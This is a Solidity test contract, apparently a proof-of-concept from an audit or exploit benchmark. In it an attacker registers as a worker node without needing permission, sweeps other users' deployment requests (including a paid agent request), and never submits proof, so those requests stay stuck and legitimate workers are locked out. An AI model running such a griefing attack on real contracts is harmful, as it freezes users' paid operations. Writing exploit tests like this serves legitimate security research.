// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L00_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address legitWorker = makeAddr("legitWorker");
    address user1 = makeAddr("user1");
    address user2 = makeAddr("user2");
    address paidUser = makeAddr("paidUser");

    function _newRequest(address u) internal returns (bytes32 pid, bytes32 rid) {
        vm.prank(u);
        pid = blueprint.createProjectID();
        vm.prank(u);
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(user1);
        _victim(user2);
        _victim(paidUser);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // attacker registers as a worker node (permissionless)
        vm.prank(attacker);
        blueprint.setWorkerPublicKey("evil-key");

        // paid user creates an agent (pays 100e18)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(paidUser, 1000e18);
        vm.prank(paidUser);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(paidUser);
        blueprint.createAgentWithToken(bytes32("paidProj"), "prop", address(0), "https://s", address(mockToken));

        // user1 creates a request; legit worker claims it (before attack)
        (bytes32 pid1, bytes32 rid1) = _newRequest(user1);
        bytes memory data1 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pid1, rid1
        );
        vm.prank(legitWorker);
        bool okBefore = _probe("claimDeploymentRequest", address(blueprint), data1);
        assertTrue(okBefore, "probe before failed");

        // user2 creates a fresh request; attacker sweeps it
        (bytes32 pid2, bytes32 rid2) = _newRequest(user2);
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, rid2); // status -> Pickup, worker = attacker
        // attacker never submits proof

        // fresh legitimate operation of the same kind now reverts
        bytes memory data2 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pid2, rid2
        );
        vm.prank(legitWorker);
        bool okAfter = _probe("claimDeploymentRequest", address(blueprint), data2);
        assertFalse(okAfter, "legit worker could still claim");

        // paid user's request also swept by attacker, permanently stuck
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(bytes32("paidProj"), blueprint.getLatestDeploymentRequestID(paidUser));
        assertEq(
            uint256(blueprint.requestDeploymentStatus(rid2).status), 2, "not Pickup"
        );
    }
}
